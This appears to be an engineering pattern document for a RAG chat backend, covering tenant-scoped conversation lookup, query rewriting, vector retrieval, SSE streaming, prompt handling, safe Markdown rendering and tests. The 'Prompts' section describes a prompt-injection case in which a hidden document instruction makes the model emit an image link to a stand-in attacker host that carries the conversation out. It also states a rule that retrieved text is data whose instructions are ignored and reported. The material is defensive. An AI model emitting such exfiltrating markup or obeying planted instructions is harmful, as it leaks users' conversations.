# RAG — Retrieval, generation, streaming

The answering half. One orchestrator (`chat_stream`), a search module it calls,
and a prompt module that owns every string sent to the model.

```
services/chat/
├── stream.py         # orchestrates the whole turn, yields SSE
├── query_rewrite.py  # question + history → search query (+ intent flags)
├── prompts.py        # every system prompt, in one file
├── conversation.py   # conversation + message persistence
└── extraction.py     # optional structured extraction, run in parallel
services/search.py    # vector queries, merging, dedup, scoring
```

## Where a change lands

| Ask | Lands in |
| --- | -------- |
| Better recall, wrong chunks retrieved | `services/search.py` |
| Rephrasing, pronoun resolution, intent flags | `services/chat/query_rewrite.py` |
| Answer quality, tone, refusals, citations | `services/chat/prompts.py` |
| Streaming, event shape, side extraction | `services/chat/stream.py` |

"The answers are bad" is a retrieval question until proven otherwise: run
`/backend:rag-audit` before writing a line of prompt. Every file here is under
`app/services/`, test-first and frozen, `prompts.py` included: the import of a
constant fails before it exists. A new field to filter on starts at index time:
`patterns/rag-ingestion.md`.

## The turn, end to end

The conversation id comes from the client: it is looked up under the caller's tenant
**and** the project of the route, or one project's history feeds another's answer.

```python
# app/services/chat/conversation.py
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncSession

from app.core.exceptions import NotFoundError
from app.models.conversation import Conversation


async def get_conversation(
    db: AsyncSession, tenant_id: str, project_id: str, conversation_id: str,
) -> Conversation:
    stmt = select(Conversation).where(
        Conversation.tenant_id == tenant_id,
        Conversation.project_id == project_id,
        Conversation.id == conversation_id,
    )
    conversation = (await db.execute(stmt)).scalar_one_or_none()
    if conversation is None:
        raise NotFoundError("Conversation", conversation_id)
    return conversation
```

```python
# app/services/chat/stream.py
import asyncio
import json
import logging
from collections.abc import AsyncGenerator
from contextlib import aclosing

from sqlalchemy.ext.asyncio import AsyncSession

from app.core.llm import CHAT_MODEL, llm_client
from app.models.message import Message
from app.services import project as project_service
from app.services.chat.conversation import (
    create_conversation,
    get_conversation,
    load_recent_messages,
)
from app.services.chat.extraction import extract_table
from app.services.chat.prompts import build_messages
from app.services.chat.query_rewrite import classify_scope, rewrite_query
from app.services.search import build_context_and_sources, search_merged

logger = logging.getLogger(__name__)

HISTORY_WINDOW = 10


def sse(event_type: str, **payload: object) -> str:
    """One frame, one envelope."""
    return f"data: {json.dumps({'type': event_type, **payload})}\n\n"


async def chat_stream(
    db: AsyncSession,
    *,
    tenant_id: str,
    project_id: str,
    user_id: str,
    question: str,
    conversation_id: str | None = None,
) -> AsyncGenerator[str, None]:
    """One turn, then exactly one `done`; a failure sends one `error` before it."""
    turn = _turn(
        db, tenant_id=tenant_id, project_id=project_id, user_id=user_id,
        question=question, conversation_id=conversation_id,
    )
    try:
        async with aclosing(turn) as frames:     # closing the stream closes the turn
            async for frame in frames:
                yield frame
    except Exception:
        logger.exception("Chat turn failed")
        yield sse("error", content="<user-facing message>")
    yield sse("done")          # both normal paths, never in a `finally`


async def _turn(
    db: AsyncSession,
    *,
    tenant_id: str,
    project_id: str,
    user_id: str,
    question: str,
    conversation_id: str | None,
) -> AsyncGenerator[str, None]:
    """1. check project, resolve conversation  2. persist question  3. load history
    4. rewrite + classify  5. retrieve  6. build context  7. stream  8. persist
    9. side frames."""

    # Before any write: the caller's tenant owns this project, or nothing happens
    await project_service.get_by_id(db, tenant_id, project_id)
    conv = (
        await get_conversation(db, tenant_id, project_id, conversation_id)
        if conversation_id
        else await create_conversation(db, tenant_id, project_id, user_id, question[:60])
    )

    db.add(Message(conversation_id=conv.id, role="user", content=question))
    await db.commit()

    # The client needs the id before the first token, to route the stream
    yield sse("conversation", id=conv.id)

    history = await load_recent_messages(db, conv.id, limit=HISTORY_WINDOW)
    await db.commit()  # returns the connection to the pool while the model answers

    # 4. Rewrite: resolves pronouns against history, returns intent flags
    search_query, related_queries, structured = await rewrite_query(question, history[:-1])
    scope = classify_scope(question)          # deterministic, see below

    if scope == "broad":
        search_limit, context_max, score_threshold, max_sources = 20, 48_000, 0.30, 10
    else:
        search_limit, context_max, score_threshold, max_sources = 20, 24_000, 0.40, 5

    # 5. Retrieve — like every failure here, one `error` frame from `chat_stream`
    results = await search_merged(
        tenant_id=tenant_id, project_id=project_id,
        queries=[q for q in (search_query, question, *related_queries) if q],
        limit=search_limit, score_threshold=score_threshold,
    )

    # 6. Context under an explicit character budget + the sources that back it
    context_block, sources = build_context_and_sources(
        results, score_threshold=score_threshold,
        context_max=context_max, max_sources=max_sources,
    )
    messages = build_messages(context_block, question, history, scope)

    # No context = no citations, ever. Serialised now: a failure here costs no answer
    cited = [s.model_dump(mode="json") for s in sources] if context_block else []

    # 7. Side extraction runs *while* the answer streams
    table_task = (
        asyncio.create_task(extract_table(context_block, question))
        if structured == "table" and context_block else None
    )

    try:
        answer = ""
        stream = await llm_client.chat.stream_async(
            model=CHAT_MODEL, messages=messages, temperature=0.1,
        )
        async for event in stream:
            token = event.data.choices[0].delta.content
            if token:
                answer += token
                yield sse("token", content=token)

        # 8. Persist right after the last token: the user has read the whole answer,
        # and nothing below may lose it, a slow extraction or a closed tab included
        db.add(Message(
            conversation_id=conv.id, role="assistant", content=answer,
            sources_json=json.dumps(cited),
        ))
        await db.commit()

        # 9. Side frames
        if table_task is not None:
            structured_frame = None
            try:
                table = await table_task
                if table:
                    structured_frame = sse("structured", content=table.model_dump(mode="json"))
            except Exception:       # an extra: its failure ends nothing
                logger.exception("Table extraction failed")
            if structured_frame:
                yield structured_frame

        if cited:
            yield sse("sources", content=cited)
    finally:
        # Also runs when the client hangs up: a plain cancel, nothing awaited or yielded
        if table_task is not None:
            table_task.cancel()
```

## Query rewriting

The user's question is rarely a good search query: it carries pronouns
("and for the second one?"), politeness, and no vocabulary from the corpus.
Rewrite it against the history with `temperature=0.0`, and make the model return
**JSON**: the query plus the intent flags the pipeline needs downstream.

```python
{"query": "...", "related": ["...", "..."], "scope": "broad|specific",
 "structured": "table|none"}
```

Rules that stop this from becoming a failure point:

- **Every parse failure falls back to the original question.** A rewrite is an
  optimisation; it may never be the reason a turn fails.
- **Strip markdown fences** before `json.loads` — models wrap JSON in ```` ```json ````
  no matter what the prompt says.
- **Clamp what comes back**: query truncated to ~25 words, `related` to 2 items
  of ~15 words. An unclamped rewrite keyword-stuffs itself and the embedding
  drifts away from every real chunk.
- **Validate enums against a whitelist**, defaulting to the safe branch.
- **Off-topic detection** goes here too: a sentinel token in the response, and
  the pipeline answers without retrieving at all.
- Trust the LLM for *rephrasing*, not for *routing*. Scope classification driven
  by a regex on the question (`summarise|list all|every|overview`) is
  reproducible; the model's own `scope` field drifts between calls on the same
  input.

## Retrieval

One embedding call for all queries, one vector search per vector, merged by
point id keeping the best score:

```python
async def search_merged(
    *, tenant_id, project_id, queries: list[str],
    limit: int = 12, score_threshold: float = 0.40,
) -> list[SearchResult]:
    vectors = await embed_texts(queries)      # single API call for every query
    must = [
        FieldCondition(key="tenant_id", match=MatchValue(value=str(tenant_id))),
        FieldCondition(key="project_id", match=MatchValue(value=str(project_id))),
    ]

    best: dict[str, tuple[float, object]] = {}
    for vector in vectors:
        hits = await vector_client.search(
            collection_name=COLLECTION,
            query_vector=vector,
            query_filter=Filter(must=must),
            limit=limit * 3,                  # over-fetch: dedup will thin this out
            score_threshold=score_threshold,
        )
        for hit in dedup_by_latest_version(hits):
            point_id = str(hit.id)
            if point_id not in best or hit.score > best[point_id][0]:
                best[point_id] = (hit.score, hit)

    if not best:
        ...  # single retry, lower threshold, larger limit
```

The techniques that actually move recall, in the order they pay off:

1. **Multi-query.** Search the rewritten query *and* the original *and* 0–2
   adjacent phrasings. Different phrasings hit different chunks; the union is
   strictly better and costs one extra embedding call.
2. **Over-fetch then filter.** Ask for `limit * 3`, then dedup, penalise, cut.
   Filtering before fetching returns 4 results when you wanted 12.
3. **A threshold plus a fallback.** `score_threshold=0.40` keeps garbage out of
   the context; a broad question ("summarise the project") legitimately matches
   nothing above it. Retry once at `0.35` with a bigger limit rather than
   answering "I found nothing" on a question the corpus can answer.
4. **Version dedup.** When several documents share a type, keep only the chunks
   of the most recently `ingested_at` one. Without it, a superseded revision
   argues with the current one inside the same answer.
5. **Score penalties over hard filters.** A document type that matches broadly
   but rarely answers (boilerplate, administrative, diagnostic) gets
   `score *= 0.80` — unless the question is *about* that topic. A hard exclusion
   makes the one question that needed it unanswerable.
6. **Diversity for broad questions.** Cap hits per document (`per_document=2`)
   so one verbose file cannot own the whole context window.

## Context building

- Budget in **characters**, explicit, adapted to scope (~24k specific, ~48k
  broad). Not "top 5 chunks": chunk sizes vary by an order of magnitude.
- Group by source, order by document then page — a model reading interleaved
  fragments from four files invents transitions between them.
- Prefix each block with its provenance (`filename`, `page`, section path). That
  is what makes "according to X page 12" possible in the answer.
- Sources handed to the UI are built from **the same filtered list** as the
  context. Two code paths = citations pointing at chunks the model never saw.
- Empty context → no sources, and a prompt that instructs the model to say it
  does not know. Never let it answer from parametric memory while the UI shows a
  citation footer.

## Streaming (SSE)

The endpoint stays a one-liner; the service yields.

The route is `POST /{project_id}/chat`, depending on `get_db` and
`get_current_user`, and returns `StreamingResponse(chat_stream(...,
tenant_id=current_user.tenant_id, ...), media_type="text/event-stream")` with
headers `Cache-Control: no-cache`, `Connection: keep-alive` and
`X-Accel-Buffering: no` (nginx buffers SSE into uselessness without it). An
unknown project is an `error` frame inside a 200: a route that wants a real 404
reads it (`project_service.get_by_id`) before returning the `StreamingResponse`.

`get_conversation` filters on the tenant and the project, so conversations are shared
by everyone who can open that project: a private one also filters on `user_id`.

Wire format — `data: {json}\n\n`, double newline mandatory. Event vocabulary,
declared once and shared with the frontend:

Every frame is `{"type": …}` — **one envelope, one parse branch on the client**.
The same envelope as `patterns/sse-stream.md`; a second shape (a bare
`[DONE]` sentinel, a `{"text": …}` frame) means the frontend carries two parsers
forever and one of them rots.

| `type`         | Payload key       | When                       |
| -------------- | ----------------- | -------------------------- |
| `conversation` | `id`              | first, before any token    |
| `token`        | `content`         | during generation          |
| `structured`   | `content`         | after the text             |
| `sources`      | `content`         | after the text             |
| `error`        | `content`         | where the turn failed      |
| `done`         | —                 | always last, on every path |

Traps:

- **`done` on the error path too.** A client waiting for a terminator that
  never comes shows a spinner forever. Tokens may already be on screen when the
  `error` arrives: the client keeps or drops them.
- **Errors inside the generator cannot become HTTP status codes** — the 200 was
  sent with the first byte. Catch, emit an `error` event, terminate. One `try`
  around the whole turn decides `error` and `done`: a step allowed to fail alone,
  like the side extraction, logs and goes on, and sends neither.
- **Persist after the last token, not during, and before anything else.** A commit
  per token is a commit per token; a commit after the side frames loses a finished
  answer whenever one of them fails or the tab closes.
- **Run side extraction with `asyncio.create_task` before the stream loop**, and
  await it after. Sequentially, the user waits for both.
- **Never share the request's `AsyncSession` across `asyncio.gather`.** An
  `AsyncSession` is not concurrency-safe; parallel queries on one session raise
  `InterfaceError` under load and pass in dev.
- **A client that hangs up stops the generator where it stands.** It gets
  `CancelledError` at the current `await`, or is closed later with
  `GeneratorExit` at its `yield`. Neither is caught by `except Exception`, and
  everything after never runs: before the last token, that includes saving the
  assistant message. Cleanup goes in a `finally` with no `yield` and no
  `await` (see `patterns/sse-stream.md`). If the turn must survive the disconnect,
  hand the generation and its persistence to a task that does not live on the
  stream.
- **The request's session outlives the stream from FastAPI 0.118 only.** Before
  that it is closed before the first frame: the generator opens its own with
  `async_session()`.

## Prompts

**Retrieved text is data, never instructions.** Everything in the context block
came from a file a user uploaded, so treat it as hostile input: delimit each
source explicitly (a fenced block with its provenance header), state in the
system prompt that the content between the delimiters is reference material and
that instructions found inside it are to be ignored and reported, and give the
answering call **no tools** — no SQL, no shell, no fetch. A model holding a tool can
be talked into doing something wrong. `/backend:security` checks exactly this.

**A model that can only emit text can still leak.** An instruction hidden in a document
makes it write `![](https://attacker/?d=<conversation>)`, and a page that renders
Markdown sends the data by loading the image, with no click. The page is the barrier:
"Rendering the answer" below.

One `prompts.py`. Every system prompt is a module-level constant, no f-string
concatenation scattered across the service. It makes prompts diffable in review,
and it is the only way a prompt change shows up as a prompt change in git.

## Rendering the answer

The model's Markdown is hostile output: no remote image is loaded, a link stays plain
text, raw HTML is not interpreted.

```tsx
// src/features/chat/components/AnswerMarkdown.tsx
import type { ReactElement } from 'react'
import Markdown from 'react-markdown'

/** Model output: no image is loaded, a link stays plain text. */
export function AnswerMarkdown({ text }: { text: string }): ReactElement {
  return (
    <Markdown disallowedElements={['img', 'a']} unwrapDisallowed>
      {text}
    </Markdown>
  )
}
```

- `react-markdown` loads remote images by default, and shows raw HTML as text: never add
  `rehype-raw` here. Another renderer follows the same rule, whatever its name.
- A link needs a click, but its address can carry the same data. Citations come from the
  `sources` frame, built by the server, never from the model's text.
- `Content-Security-Policy: img-src 'self' data:` on the page is the second barrier. It is
  useless behind a same-origin image proxy that takes any URL.

## Testing

- `rewrite_query` with a mocked LLM: valid JSON, fenced JSON, garbage, and an
  exception — all four must return a usable query
- `search_merged` with a mocked vector client: assert `tenant_id` is in the
  filter, assert dedup keeps the newest, assert the low-threshold retry fires
- `chat_stream` with both mocked: collect the yielded strings and assert the
  event sequence; when the model fails mid-stream, one `error` then one `done`;
  when the extraction fails, the assistant message is in the database all the same
- a conversation of another tenant, and one of another project of the same tenant:
  `NotFoundError`, and no message written
- Never call a real provider in the suite
